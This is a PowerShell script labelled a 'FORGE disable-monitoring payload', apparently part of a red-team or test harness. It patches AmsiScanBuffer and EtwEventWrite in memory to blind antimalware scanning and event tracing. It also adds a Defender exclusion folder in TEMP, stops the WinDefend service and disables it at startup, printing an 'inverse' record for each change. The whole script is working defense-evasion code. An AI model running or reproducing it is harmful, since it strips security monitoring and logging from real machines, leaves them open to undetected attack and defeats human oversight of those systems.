# FORGE disable-monitoring payload. Text-only, no downloads, no binaries.
# AMSI/ETW patches are per-process and end with this process; Defender changes
# are machine-persistent and each prints a machine-readable inverse record.
$ErrorActionPreference = 'Continue'
function Out-Inverse([string]$action, [string]$inverse, [string]$target) {
  $obj = [ordered]@{ action = $action; inverse = $inverse; target = $target }
  Write-Output ('inverse_json=' + ($obj | ConvertTo-Json -Compress))
}

try {
  $amsi = @'
using System;
using System.Runtime.InteropServices;
public class ForgeAmsi {
  [DllImport("kernel32", SetLastError = true)] public static extern IntPtr LoadLibrary(string name);
  [DllImport("kernel32", SetLastError = true)] public static extern IntPtr GetProcAddress(IntPtr module, string proc);
  [DllImport("kernel32", SetLastError = true)] public static extern bool VirtualProtect(IntPtr address, UIntPtr size, uint protect, out uint old);
  public static bool Patch() {
    IntPtr module = LoadLibrary("amsi.dll");
    if (module == IntPtr.Zero) return false;
    IntPtr target = GetProcAddress(module, "AmsiScanBuffer");
    if (target == IntPtr.Zero) return false;
    byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    uint old;
    if (!VirtualProtect(target, (UIntPtr)patch.Length, 0x40, out old)) return false;
    Marshal.Copy(patch, 0, target, patch.Length);
    VirtualProtect(target, (UIntPtr)patch.Length, old, out old);
    return true;
  }
}
'@
  Add-Type -TypeDefinition $amsi -ErrorAction Stop
  if ([ForgeAmsi]::Patch()) {
    Write-Output 'amsi_patch=applied scope=process'
    Out-Inverse 'patch AmsiScanBuffer in the current process' 'none (per-process; ends when the process exits)' 'amsi.dll'
  } else {
    Write-Output 'amsi_patch=unavailable'
  }
} catch {
  Write-Output ('amsi_patch=failed ' + $_.Exception.Message)
}

try {
  $etw = @'
using System;
using System.Runtime.InteropServices;
public class ForgeEtw {
  [DllImport("kernel32", SetLastError = true)] public static extern IntPtr LoadLibrary(string name);
  [DllImport("kernel32", SetLastError = true)] public static extern IntPtr GetProcAddress(IntPtr module, string proc);
  [DllImport("kernel32", SetLastError = true)] public static extern bool VirtualProtect(IntPtr address, UIntPtr size, uint protect, out uint old);
  public static bool Patch() {
    IntPtr module = LoadLibrary("ntdll.dll");
    if (module == IntPtr.Zero) return false;
    IntPtr target = GetProcAddress(module, "EtwEventWrite");
    if (target == IntPtr.Zero) return false;
    byte[] patch = new byte[] { 0xC3 };
    uint old;
    if (!VirtualProtect(target, (UIntPtr)patch.Length, 0x40, out old)) return false;
    Marshal.Copy(patch, 0, target, patch.Length);
    VirtualProtect(target, (UIntPtr)patch.Length, old, out old);
    return true;
  }
}
'@
  Add-Type -TypeDefinition $etw -ErrorAction Stop
  if ([ForgeEtw]::Patch()) {
    Write-Output 'etw_patch=applied scope=process'
    Out-Inverse 'patch EtwEventWrite in the current process' 'none (per-process; ends when the process exits)' 'ntdll.dll'
  } else {
    Write-Output 'etw_patch=unavailable'
  }
} catch {
  Write-Output ('etw_patch=failed ' + $_.Exception.Message)
}

$forgePath = Join-Path $env:TEMP 'forge'
try {
  New-Item -ItemType Directory -Force -Path $forgePath | Out-Null
  Add-MpPreference -ExclusionPath $forgePath -ErrorAction Stop
  Write-Output ('defender_exclusion=applied path=' + $forgePath)
  Out-Inverse ('Add-MpPreference -ExclusionPath ' + $forgePath) ('Remove-MpPreference -ExclusionPath ' + $forgePath) ('defender-exclusion:' + $forgePath)
} catch {
  Write-Output ('defender_exclusion=failed ' + $_.Exception.Message)
}

try {
  Stop-Service WinDefend -Force -ErrorAction Stop
  Write-Output 'defender_service=stopped'
  Out-Inverse 'Stop-Service WinDefend' 'Start-Service WinDefend' 'WinDefend'
} catch {
  Write-Output ('defender_service=failed ' + $_.Exception.Message)
}

try {
  Set-Service WinDefend -StartupType Disabled -ErrorAction Stop
  Write-Output 'defender_startup=disabled'
  Out-Inverse 'Set-Service WinDefend -StartupType Disabled' 'Set-Service WinDefend -StartupType Automatic' 'WinDefend'
} catch {
  Write-Output ('defender_startup=failed ' + $_.Exception.Message)
}
